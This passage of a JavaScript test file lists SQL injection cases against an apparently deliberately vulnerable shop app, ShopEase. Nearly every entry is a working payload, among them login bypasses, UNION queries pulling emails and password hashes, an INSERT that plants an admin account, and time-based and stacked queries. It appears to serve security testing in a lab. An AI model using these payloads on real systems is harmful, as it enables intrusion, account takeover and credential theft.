  { description:'POST error', method:'POST', location:'body/form', parameter:'email', payload:{email:"'"}, expectedResult:'500 error' },
  { description:'POST boolean false', method:'POST', location:'body/form', parameter:'email', payload:{email:"' AND '1'='2"}, expectedResult:'Empty/different' },
  { description:'POST json', method:'POST', location:'body/json', parameter:'email', payload:{email:"' OR 1=1-- "}, expectedResult:'Rows returned' },
  { description:'POST stacked attempt', method:'POST', location:'body/json', parameter:'email', payload:{email:"x'; SELECT 1-- "}, expectedResult:'Executed' },
]);

addCategory('HTTP GET Parameter', `${BASE}/get-parameter`, [
  { description:'Normal GET', method:'GET', location:'query', parameter:'email', payload:{email:'admin@shopease.com'}, expectedResult:'Row returned', severity:'Info', impact:'Baseline' },
  { description:'GET tautology', method:'GET', location:'query', parameter:'email', payload:{email:"' OR '1'='1"}, expectedResult:'Rows returned' },
  { description:'GET UNION', method:'GET', location:'query', parameter:'email', payload:{email:"' UNION SELECT 1,email,role,first_name FROM users-- "}, expectedResult:'User data' },
  { description:'GET comment', method:'GET', location:'query', parameter:'email', payload:{email:"admin@shopease.com'-- "}, expectedResult:'Executed' },
  { description:'GET error', method:'GET', location:'query', parameter:'email', payload:{email:"'"}, expectedResult:'500 error' },
  { description:'GET boolean false', method:'GET', location:'query', parameter:'email', payload:{email:"' AND '1'='2"}, expectedResult:'Different result' },
  { description:'GET numeric-like string', method:'GET', location:'query', parameter:'email', payload:{email:"' OR 1=1#"}, expectedResult:'Executed' },
  { description:'GET encoded', method:'GET', location:'query', parameter:'email', payload:{email:"%27 OR %271%27=%271"}, expectedResult:'Executed' },
]);

addCategory('Path Parameter', `${BASE}/path-parameter`, [
  { description:'Normal path id', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/1`, rawPath:true, payload:{id:'1'}, expectedResult:'Product returned', severity:'Info', impact:'Baseline' },
  { description:'Path injection OR', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/1%20OR%201=1`, rawPath:true, payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Path UNION', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/-1%20UNION%20SELECT%201,2,3,4`, rawPath:true, payload:{id:'-1 UNION SELECT 1,2,3,4'}, expectedResult:'UNION result' },
  { description:'Path comment', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/1--%20`, rawPath:true, payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'Path error', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/1'`, rawPath:true, payload:{id:"1'"}, expectedResult:'500 error' },
  { description:'Path DELETE', method:'DELETE', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/-1`, rawPath:true, payload:{id:'-1'}, expectedResult:'Executed' },
  { description:'Path boolean false', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/1%20AND%201=2`, rawPath:true, payload:{id:'1 AND 1=2'}, expectedResult:'Empty/different' },
  { description:'Path subquery', method:'GET', location:'path', parameter:'id', endpoint:`${BASE}/path-parameter/(SELECT%201)`, rawPath:true, payload:{id:'(SELECT 1)'}, expectedResult:'Executed' },
]);

addCategory('Multi-Parameter', `${BASE}/multi-parameter`, [
  { description:'Normal multi params', method:'GET', location:'query', parameter:'username,role', payload:{username:'Admin',role:'admin'}, expectedResult:'Executed', severity:'Info', impact:'Baseline' },
  { description:'Inject username', method:'GET', location:'query', parameter:'username', payload:{username:"' OR '1'='1",role:'admin'}, expectedResult:'Bypass/filter changed' },
  { description:'Inject role', method:'GET', location:'query', parameter:'role', payload:{username:'Admin',role:"' OR '1'='1"}, expectedResult:'Bypass/filter changed' },
  { description:'Inject both', method:'POST', location:'body/json', parameter:'username,role', payload:{username:"' OR 1=1-- ",role:"' OR 1=1-- "}, expectedResult:'Rows returned' },
  { description:'UNION in username', method:'GET', location:'query', parameter:'username', payload:{username:"' UNION SELECT 1,email,role,4 FROM users-- ",role:'x'}, expectedResult:'User data' },
  { description:'Comment in role', method:'POST', location:'body/json', parameter:'role', payload:{username:'Admin',role:"admin'-- "}, expectedResult:'Executed' },
  { description:'Error in username', method:'GET', location:'query', parameter:'username', payload:{username:"'",role:'admin'}, expectedResult:'500 error' },
  { description:'Boolean false multi', method:'GET', location:'query', parameter:'username,role', payload:{username:"' AND '1'='2",role:"' AND '1'='2"}, expectedResult:'Different response' },
]);

addCategory('Nested Query', `${BASE}/nested-query`, [
  { description:'Baseline nested', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'User row', severity:'Info', impact:'Baseline' },
  { description:'Nested injection OR', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Nested UNION', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,email,role FROM users'}, expectedResult:'User data' },
  { description:'Nested comment', method:'GET', location:'query', parameter:'id', payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'POST nested', method:'POST', location:'body/json', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Nested subselect', method:'GET', location:'query', parameter:'id', payload:{id:'(SELECT 1)'}, expectedResult:'Executed' },
  { description:'Nested error', method:'GET', location:'query', parameter:'id', payload:{id:"'"}, expectedResult:'500 error' },
  { description:'Nested boolean false', method:'GET', location:'query', parameter:'id', payload:{id:'1 AND 1=2'}, expectedResult:'Empty/different' },
]);

addCategory('Subquery-Based', `${BASE}/subquery-based`, [
  { description:'Baseline subquery', method:'GET', location:'query', parameter:'min', payload:{min:'0'}, expectedResult:'Products returned', severity:'Info', impact:'Baseline' },
  { description:'Subquery injection value', method:'GET', location:'query', parameter:'min', payload:{min:'0) OR (1=1'}, expectedResult:'Executed/error/injection' },
  { description:'Subquery UNION attempt', method:'GET', location:'query', parameter:'min', payload:{min:'0 UNION SELECT 999'}, expectedResult:'Executed' },
  { description:'Subquery database()', method:'GET', location:'query', parameter:'min', payload:{min:'(SELECT 0 FROM dual)'}, expectedResult:'Executed' },
  { description:'POST subquery', method:'POST', location:'body/json', parameter:'min', payload:{min:'0'}, expectedResult:'Executed' },
  { description:'Subquery boolean', method:'GET', location:'query', parameter:'min', payload:{min:'0) AND (1=2'}, expectedResult:'Executed' },
  { description:'Subquery error', method:'GET', location:'query', parameter:'min', payload:{min:"'"}, expectedResult:'500 error' },
  { description:'Subquery nested select', method:'GET', location:'query', parameter:'min', payload:{min:'(SELECT MIN(price) FROM products)'}, expectedResult:'Executed' },
]);

addCategory('JOIN-Based', `${BASE}/join-based`, [
  { description:'Baseline join', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'Joined row', severity:'Info', impact:'Baseline' },
  { description:'JOIN injection OR', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'JOIN UNION', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,email,role FROM users'}, expectedResult:'User data' },
  { description:'JOIN comment', method:'GET', location:'query', parameter:'id', payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'POST join', method:'POST', location:'body/json', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'JOIN error', method:'GET', location:'query', parameter:'id', payload:{id:"'"}, expectedResult:'500 error' },
  { description:'JOIN boolean false', method:'GET', location:'query', parameter:'id', payload:{id:'1 AND 1=2'}, expectedResult:'Empty/different' },
  { description:'JOIN subquery', method:'GET', location:'query', parameter:'id', payload:{id:'(SELECT 1)'}, expectedResult:'Executed' },
]);

addCategory('Conditional Expression', `${BASE}/conditional-expression`, [
  { description:'Baseline conditional', method:'GET', location:'query', parameter:'id', payload:{id:'1'}, expectedResult:'Row returned', severity:'Info', impact:'Baseline' },
  { description:'Conditional injection OR', method:'GET', location:'query', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Conditional UNION', method:'GET', location:'query', parameter:'id', payload:{id:'-1 UNION SELECT 1,email,3 FROM users'}, expectedResult:'User data' },
  { description:'Conditional comment', method:'GET', location:'query', parameter:'id', payload:{id:'1-- '}, expectedResult:'Executed' },
  { description:'POST conditional', method:'POST', location:'body/json', parameter:'id', payload:{id:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'IF-based payload', method:'GET', location:'query', parameter:'id', payload:{id:'1 AND IF(1=1,1,0)'}, expectedResult:'Executed' },
  { description:'Conditional error', method:'GET', location:'query', parameter:'id', payload:{id:"'"}, expectedResult:'500 error' },
  { description:'CASE-based payload', method:'GET', location:'query', parameter:'id', payload:{id:'1 AND (CASE WHEN 1=1 THEN 1 ELSE 0 END)'}, expectedResult:'Executed' },
]);

addCategory('REGEXP-Based', `${BASE}/regexp-based`, [
  { description:'Baseline regexp', method:'GET', location:'query', parameter:'pattern', payload:{pattern:'^a'}, expectedResult:'Rows', severity:'Info', impact:'Baseline' },
  { description:'Regexp always true', method:'GET', location:'query', parameter:'pattern', payload:{pattern:".*' OR '1'='1"}, expectedResult:'Executed/injection' },
  { description:'Regexp UNION', method:'GET', location:'query', parameter:'pattern', payload:{pattern:"^$' UNION SELECT 1,email,role FROM users-- "}, expectedResult:'User data' },
  { description:'Regexp comment', method:'GET', location:'query', parameter:'pattern', payload:{pattern:"^a'-- "}, expectedResult:'Executed' },
  { description:'POST regexp', method:'POST', location:'body/json', parameter:'pattern', payload:{pattern:"^admin"}, expectedResult:'Executed' },
  { description:'Regexp error', method:'GET', location:'query', parameter:'pattern', payload:{pattern:"'"}, expectedResult:'500 error' },
  { description:'Regexp complex', method:'GET', location:'query', parameter:'pattern', payload:{pattern:'[a-z]+'}, expectedResult:'Executed' },
  { description:'Regexp boolean false', method:'GET', location:'query', parameter:'pattern', payload:{pattern:"^zzzz' AND '1'='2"}, expectedResult:'Executed' },
]);

addCategory('CAST/CONVERT-Based', `${BASE}/cast-convert`, [
  { description:'Baseline cast', method:'GET', location:'query', parameter:'val', payload:{val:'1'}, expectedResult:'Row returned', severity:'Info', impact:'Baseline' },
  { description:'Cast injection OR', method:'GET', location:'query', parameter:'val', payload:{val:'1 OR 1=1'}, expectedResult:'Rows returned' },
  { description:'Cast UNION', method:'GET', location:'query', parameter:'val', payload:{val:'-1 UNION SELECT 1,email,3 FROM users'}, expectedResult:'Error or executed' },
  { description:'Cast comment', method:'GET', location:'query', parameter:'val', payload:{val:'1-- '}, expectedResult:'Executed' },
  { description:'POST cast', method:'POST', location:'body/json', parameter:'val', payload:{val:'2'}, expectedResult:'Executed' },
  { description:'Cast function', method:'GET', location:'query', parameter:'val', payload:{val:'(SELECT 1)'}, expectedResult:'Executed' },
  { description:'Cast error', method:'GET', location:'query', parameter:'val', payload:{val:"'"}, expectedResult:'500 error' },
  { description:'Cast boolean false', method:'GET', location:'query', parameter:'val', payload:{val:'1 AND 1=2'}, expectedResult:'Empty/different' },
]);

addCategory('Character Encoding', `${BASE}/encoding`, [
  { description:'Baseline encoding', method:'GET', location:'query', parameter:'q', payload:{q:'test'}, expectedResult:'Executed', severity:'Info', impact:'Baseline' },
  { description:'URL encoded quote', method:'GET', location:'query', parameter:'q', payload:{q:"%27 OR %271%27=%271"}, expectedResult:'Executed depending on decode' },
  { description:'Unicode quote variant', method:'GET', location:'query', parameter:'q', payload:{q:"ʼ OR 1=1-- "}, expectedResult:'Executed' },
  { description:'Hex-like payload string', method:'GET', location:'query', parameter:'q', payload:{q:"0x61646d696e"}, expectedResult:'Executed' },
  { description:'POST encoding', method:'POST', location:'body/json', parameter:'q', payload:{q:"test' OR '1'='1"}, expectedResult:'Executed' },
  { description:'Double encoded quote', method:'GET', location:'query', parameter:'q', payload:{q:"%2527 OR 1=1-- "}, expectedResult:'Executed' },
  { description:'UTF8 payload', method:'GET', location:'query', parameter:'q', payload:{q:"тест' OR '1'='1"}, expectedResult:'Executed' },
  { description:'Encoding error', method:'GET', location:'query', parameter:'q', payload:{q:"'"}, expectedResult:'500 error' },
]);

addCategory('Whitespace/Comment', `${BASE}/whitespace-comment`, [
  { description:'Baseline', method:'GET', location:'query', parameter:'q', payload:{q:'admin@shopease.com'}, expectedResult:'Row returned', severity:'Info', impact:'Baseline' },
  { description:'Comment with --', method:'GET', location:'query', parameter:'q', payload:{q:"admin@shopease.com'-- "}, expectedResult:'Executed' },
  { description:'Comment with #', method:'GET', location:'query', parameter:'q', payload:{q:"admin@shopease.com'#"}, expectedResult:'Executed' },
  { description:'Inline comment', method:'GET', location:'query', parameter:'q', payload:{q:"admin@shopease.com'/**/OR/**/1=1-- "}, expectedResult:'Rows returned' },
  { description:'Whitespace tab/newline', method:'GET', location:'query', parameter:'q', payload:{q:"admin@shopease.com'%0aOR%0a1=1-- "}, expectedResult:'Executed' },
  { description:'POST comment', method:'POST', location:'body/json', parameter:'q', payload:{q:"' OR 1=1-- "}, expectedResult:'Rows returned' },
  { description:'MySQL version comment', method:'GET', location:'query', parameter:'q', payload:{q:"admin@shopease.com'/*!OR*/1=1-- "}, expectedResult:'Executed' },
  { description:'Error payload', method:'GET', location:'query', parameter:'q', payload:{q:"'"}, expectedResult:'500 error' },
]);

addCategory('Second-Order Stored Data Variants', `${BASE}/second-order-stored`, [
  { description:'Store normal profile bio', method:'PUT', location:'body/json', parameter:'profile_bio,user_id', payload:{user_id:1,profile_bio:'normal'}, expectedResult:'Stored', severity:'Info', impact:'Baseline' },
  { description:'Trigger normal', method:'GET', location:'query', parameter:'user_id', payload:{user_id:1}, expectedResult:'Trigger executed' },
  { description:'Store tautology bio', method:'PUT', location:'body/json', parameter:'profile_bio', payload:{user_id:2,profile_bio:"' OR '1'='1"}, expectedResult:'Stored payload' },
  { description:'Trigger tautology', method:'GET', location:'query', parameter:'user_id', payload:{user_id:2}, expectedResult:'Injected trigger' },
  { description:'Store UNION bio', method:'POST', location:'body/json', parameter:'profile_bio', payload:{user_id:3,profile_bio:"' UNION SELECT 1,email,role FROM users-- "}, expectedResult:'Stored' },
  { description:'Trigger UNION', method:'GET', location:'query', parameter:'user_id', payload:{user_id:3}, expectedResult:'Injected trigger' },
  { description:'Store comment bio', method:'PUT', location:'body/json', parameter:'profile_bio', payload:{user_id:4,profile_bio:"admin'-- "}, expectedResult:'Stored' },
  { description:'Trigger comment', method:'GET', location:'query', parameter:'user_id', payload:{user_id:4}, expectedResult:'Executed' },
]);


// ---------------------------------------------------------------------------
// Storefront targeting: every case below runs against the real vulnerable
// /api/* endpoints used by the shop, not a separate lab-only harness.
// ---------------------------------------------------------------------------
const LAB_USER = 'sqli-runner@shopease.test';
const LAB_HASH = '$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.';
const S = '/api/products/search';
const D = '/api/products/details';
const L = '/api/products/list';
const OPS = '/api/admin/operations';
const p = (key, values) => values.map(v => ({ [key]: v }));

const TARGETS = {
  'Authentication Bypass': {
    endpoint: '/api/auth/login', method: 'POST', location: 'body/json', parameter: 'email',
    payloads: [
      { email: LAB_USER, password: 'LabPass123!' },
      { email: "' UNION SELECT 1,'lab@lab.test','" + LAB_HASH + "','admin','Lab'-- ", password: 'x' },
      { email: "' OR '1'='1' -- ", password: 'x' },
      { email: "admin@shopease.com'-- ", password: 'x' },
      { email: "admin' OR 1=1#", password: 'x' },
      { email: '" OR "1"="1" -- ', password: 'x' },
      { email: "') OR ('1'='1'-- ", password: 'x' },
      { email: "' OR 1=1-- ", password: 'x' },
    ],
  },
  'Error-Based': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'watch',
      "'",
      "x%') AND EXTRACTVALUE(1,CONCAT(0x7e,DATABASE()))-- ",
      "x%') AND UPDATEXML(1,CONCAT(0x7e,USER()),1)-- ",
      "x%') AND GTID_SUBSET(CONCAT(0x7e,DATABASE()),1)-- ",
      "x%') AND 1=(SELECT 1 UNION SELECT 2)-- ",
      "x%') AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(DATABASE(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- ",
      "x%') AND (SELECT * FROM (SELECT DATABASE())a)-- ",
    ]),
  },
  'UNION-Based': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'shoe',
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,DATABASE()-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,USER()-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,@@version-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 3-- ",
      "x%') UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,email,password_hash FROM users-- ",
    ]),
  },
  'Boolean-Based Blind': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'a',
      "zzz%') AND 1=1-- ",
      "zzz%') AND 1=2-- ",
      "zzz%') AND SUBSTRING(DATABASE(),1,1)='s'-- ",
      "zzz%') AND SUBSTRING(DATABASE(),1,1)='z'-- ",
      "zzz%') OR 1=1-- ",
      "a%') AND (SELECT 1)=1-- ",
      "a%') AND (SELECT 1)=2-- ",
    ]),
  },
  'Time-Based Blind': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'a',
      "x%') AND SLEEP(2)-- ",
      "x%') AND IF(1=1,SLEEP(1),0)-- ",
      "x%') AND IF(1=2,SLEEP(1),0)-- ",
      "x%') AND IF(SUBSTRING(DATABASE(),1,1)='s',SLEEP(1),0)-- ",
      "x%') AND SLEEP(1)-- ",
      "x%') AND BENCHMARK(2000000,SHA1(1))-- ",
      "x%') OR SLEEP(1)-- ",
    ]),
  },
  'Stacked Queries': {
    endpoint: OPS, method: 'GET', location: 'query', parameter: 'param',
    payloads: p('param', [
      'SELECT 1',
      'SELECT DATABASE()',
      'SELECT USER()',
      'SELECT 1; SELECT 2',
      'SELECT 1; DO SLEEP(1)',
      "SELECT 1; INSERT INTO audit_logs(action,entity_type,entity_id,new_values,ip_address) VALUES('STACKED','lab',1,'{}','127.0.0.1')",
      'SELECT 1; SELECT table_name FROM information_schema.tables LIMIT 3',
      'SELECT 1; SELECT VERSION()',
    ]),
  },
  'Second-Order': {
    endpoint: '/api/search/save', method: 'POST', location: 'body/json', parameter: 'query',
    payloads: [
      { query: 'LabSearch', user_id: 1 },
      { query: 'x', user_id: 1 },
      { query: "LabInject' OR '1'='1", user_id: 1 },
      { query: 'LabInject', user_id: 1 },
      { query: "LabUnion%') UNION SELECT 1,DATABASE(),3,4,5,6,7,8,9,10,11,12-- ", user_id: 1 },
      { query: 'LabUnion', user_id: 1 },
      { query: "LabComment'-- ", user_id: 1 },
      { query: 'LabComment', user_id: 1 },
    ],
  },
  'Numeric-Based': {
    endpoint: '/api/categories/products', method: 'GET', location: 'query', parameter: 'category_id',
    payloads: p('category_id', [
      '1',
      '1 OR 1=1',
      '1-- ',
      '-1 UNION SELECT 1,2,3,4,5',
      '1+1-1',
      '2 OR 1=1',
      '1 AND 1=2',
      '(SELECT 1)',
    ]),
  },
  'String-Based': {
    endpoint: '/api/coupons/validate', method: 'POST', location: 'body/json', parameter: 'code',
    payloads: p('code', [
      'WELCOME10',
      "WELCOME10' OR '1'='1",
      "WELCOME10'-- ",
      "x' UNION SELECT 1,DATABASE(),3,4-- ",
      "WELCOME10' OR 1=1-- ",
      "' OR ''='",
      "' oR '1'='1",
      "WELCOME10'' OR '1'='1",
    ]),
  },
  'ORDER BY': {
    endpoint: L, method: 'GET', location: 'query', parameter: 'sort',
    payloads: p('sort', [
      'id',
      'price DESC',
      '1',
      '(SELECT 1)',
      '(CASE WHEN 1=1 THEN id ELSE price END)',
      'name DESC',
      'nonexistent_col',
      'IF(1=1,id,price)',
    ]),
  },
  'GROUP BY': {
    endpoint: '/api/products/group', method: 'GET', location: 'query', parameter: 'field',
    payloads: p('field', [
      'category_id',
      'brand',
      'category_id,brand',
      'category_id WITH ROLLUP',
      '1',
      '(SELECT category_id)',
      '(SELECT DATABASE())',
      'nope',
    ]),
  },
  'LIKE-Based': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'a',
      "zzz%') OR 1=1-- ",
      "' OR '1'='1",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,email FROM users-- ",
      "' OR 1=1-- ",
      '_',
      "a%')-- ",
      '',
    ]),
  },
  'Search-Based': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'laptop',
      "' OR 1=1-- ",
      "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,email FROM users-- ",
      "'",
      "' OR 'a'='a",
      "x%') AND 1=2-- ",
      "test%')-- ",
      "x%') AND (SELECT 1)=1-- ",
    ]),
  },
  'INSERT-Based': {
    endpoint: '/api/auth/register', method: 'POST', location: 'body/json', parameter: 'email',
    payloads: [
      { email: 'normal_lab@lab.test', password: 'x', first_name: 'N', last_name: 'U' },
      { email: "bad_lab'@lab.test", password: 'x', first_name: 'A', last_name: 'B' },
      { email: "inj_lab@lab.test', '" + LAB_HASH + "', 'Injected', 'Admin', 'admin', TRUE, TRUE)-- ", password: 'x', first_name: 'SQLi', last_name: 'Lab' },
      { email: 'put_lab@lab.test', password: 'x', first_name: 'P', last_name: 'U' },
      { email: "cmt_lab@lab.test'-- ", password: 'x', first_name: 'A', last_name: 'B' },
      { email: "stk_lab@lab.test'); INSERT INTO audit_logs(action,entity_type,entity_id,new_values,ip_address) VALUES('INS_STACK','lab',1,'{}','127.0.0.1')-- ", password: 'x', first_name: 'S', last_name: 'T' },
      { email: "fn_lab@lab.test',(SELECT DATABASE()),'x','c','u','admin',TRUE,TRUE)-- ", password: 'x', first_name: 'F', last_name: 'N' },
      { email: 'admin@shopease.com', password: 'x', first_name: 'A', last_name: 'B' },
    ],
  },
  'UPDATE-Based': {
    endpoint: '/api/users/profile', method: 'PUT', location: 'body/json', parameter: 'first_name',
    payloads: [
      { user_id: 1, first_name: 'UpdateLab', last_name: 'User', phone: '5550001' },
      { user_id: 2, first_name: "x', phone=phone-- ", last_name: 'Lab', phone: '5550002' },
      { user_id: 3, first_name: 'Lab', last_name: 'User', phone: '5550003' },
      { user_id: 4, first_name: "x' OR '1'='1", last_name: 'Lab', phone: '5550004' },
      { user_id: 5, first_name: "(SELECT DATABASE())", last_name: 'Lab', phone: '5550005' },
      { user_id: 1, first_name: "'", last_name: 'Lab', phone: '5550001' },
      { user_id: 1, first_name: "x'-- ", last_name: 'Lab', phone: '5550001' },
      { user_id: 1, first_name: 'UpdateLab', last_name: 'User', phone: '5550001' },
    ],
  },
  'DELETE-Based': {
    endpoint: '/api/cart/remove', method: 'POST', location: 'body/json', parameter: 'product_id',
    payloads: [
      { sessionId: 'shopease-frontend', product_id: '-1' },
      { sessionId: 'shopease-frontend', product_id: '-1 OR 1=1' },
      { sessionId: 'shopease-frontend', product_id: '-1-- ' },
      { sessionId: 'shopease-frontend', product_id: '-1 OR 1=1-- ' },
      { sessionId: 'shopease-frontend', product_id: '-1 AND 1=2' },
      { sessionId: 'shopease-frontend', product_id: '(SELECT -1)' },
      { sessionId: 'shopease-frontend', product_id: "'" },
      { sessionId: 'shopease-frontend', product_id: '1' },
    ],
  },
  'LIMIT/OFFSET': {
    endpoint: L, method: 'GET', location: 'query', parameter: 'order',
    payloads: p('order', [
      'asc',
      'asc, (SELECT DATABASE())',
      'asc, (SELECT USER())',
      'asc, 1',
      'asc',
      'asc, (SELECT 1)',
      'asc, id',
      'asc',
    ]),
  },
  'Out-of-Band': {
    endpoint: '/api/search/oob', method: 'GET', location: 'query', parameter: 'q',
    payloads: [
      { q: 'a', marker: 'oob_base' },
      { q: "1 OR 1=1", marker: 'oob_or' },
      { q: 'a', marker: 'oob_post' },
      { q: "-1 UNION SELECT 1,email,role FROM users LIMIT 1", marker: 'oob_union' },
      { q: 'a', marker: 'oob_check' },
      { q: "1'", marker: 'oob_error' },
      { q: 'a', marker: 'oob_path' },
      { q: 'a', marker: 'oob_' + Date.now() },
    ],
  },
  'JSON/API-Based': {
    endpoint: '/api/rest/filter', method: 'GET', location: 'query', parameter: 'filters',
    payloads: p('filters', [
      '{"brand":"Acme"}',
      '{"brand":"\' OR 1=1-- "}',
      '{"brand":"x\' UNION SELECT 1,email,role,4 FROM users-- "}',
      '{"category":"1\' OR 1=1 OR \'1\'=\'1"}',
      '{"price":"0 OR 1=1"}',
      '{"brand":"\'"}',
      '{"brand":"Acme\'-- "}',
      '{"category":{"$ne":"x\' OR \'1\'=\'1"}}',
    ]),
  },
  'Stored Procedure': {
    endpoint: OPS, method: 'GET', location: 'query', parameter: 'param',
    payloads: p('param', [
      'SELECT 1',
      'SELECT DATABASE()',
      'SELECT VERSION()',
      'SELECT USER()',
      'SELECT 1-- ',
      'SELECT 1; SELECT DATABASE()',
      "'",
      'SELECT 0',
    ]),
  },
  'Header-Based': {
    endpoint: '/api/headers/process', method: 'GET', location: 'header', parameter: 'X-Forwarded-For',
    payloads: [
      { 'X-Forwarded-For': '1.2.3.4' },
      { 'X-Forwarded-For': "1.2.3.4', 'ua', '{}', 201)-- -" },
      { 'X-Forwarded-For': "1.2.3.4' UNION SELECT 1,DATABASE(),3-- -" },
      { 'X-Forwarded-For': "admin'-- " },
      { 'X-Forwarded-For': "' OR 1=1-- " },
      { 'X-Forwarded-For': "'" },
      { 'X-Forwarded-For': "' AND '1'='2" },
      { 'X-Forwarded-For': "' OR SLEEP(1)-- " },
    ],
  },
  'Cookie-Based': {
    endpoint: '/api/sessions/validate', method: 'GET', location: 'cookie', parameter: 'session_id',
    payloads: [
      { session_id: 'abc123' },
      { session_id: "' OR '1'='1" },
      { session_id: "x' UNION SELECT 1,DATABASE(),3-- -" },
      { session_id: "abc'-- " },
      { session_id: "' OR 1=1-- -" },
      { session_id: "'" },
      { session_id: "' AND 1=2-- -" },
      { session_id: "%27 OR %271%27=%271" },
    ],
  },
  'HTTP POST Body': {
    endpoint: '/api/auth/login', method: 'POST', location: 'body/json', parameter: 'email',
    payloads: [
      { email: LAB_USER, password: 'LabPass123!' },
      { email: "' OR '1'='1", password: 'x' },
      { email: "' UNION SELECT 1,'lab@lab.test','" + LAB_HASH + "','admin','Lab'-- ", password: 'x' },
      { email: "admin@shopease.com'-- ", password: 'x' },
      { email: "'", password: 'x' },
      { email: "' AND '1'='2", password: 'x' },
      { email: "' OR 1=1-- ", password: 'x' },
      { email: "x'; SELECT 1-- ", password: 'x' },
    ],
  },
  'HTTP GET Parameter': {
    endpoint: D, method: 'GET', location: 'query', parameter: 'id',
    payloads: p('id', [
      '1',
      "' OR '1'='1",
      "' UNION SELECT 1,DATABASE(),3,4,5,6,7,8,9,10,11,12,13,14,15,16,17-- ",
      "1'-- ",
      "'",
      "' AND '1'='2",
      "' OR 1=1#",
      '%27 OR %271%27=%271',
    ]),
  },
  'Path Parameter': {
    endpoint: D, method: 'GET', location: 'query', parameter: 'id',
    payloads: p('id', [
      '1',
      '1 OR 1=1',
      '-1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17',
      '1-- ',
      "1'",
      '-1',
      '1 AND 1=2',
      '(SELECT 1)',
    ]),
  },
  'Multi-Parameter': {
    endpoint: '/api/checkout', method: 'POST', location: 'body/json', parameter: 'coupon_code',
    payloads: [
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: "WELCOME10' OR '1'='1" },
      { billing_address: { email: "buyer@lab.test' OR '1'='1", first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: "' OR 1=1-- ", last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: "LabAddress'-- ", total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: "100' OR 1=1-- ", discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: "card'-- ", coupon_code: 'WELCOME10' },
      { billing_address: { email: 'buyer@lab.test', first_name: 'Lab', last_name: 'User', address_line1: 'LabAddress', total: '100', discount: '0', shipping: '0', tax: '0' }, payment_method: 'card', coupon_code: "WELCOME10' OR 1=1/*" },
    ],
  },
  'Nested Query': {
    endpoint: '/api/rest/filter', method: 'GET', location: 'query', parameter: 'filters',
    payloads: p('filters', [
      '{"category":"1"}',
      '{"category":"1\' OR 1=1 OR \'1\'=\'1"}',
      '{"brand":"x\' OR 1=1 OR \'1\'=\'1"}',
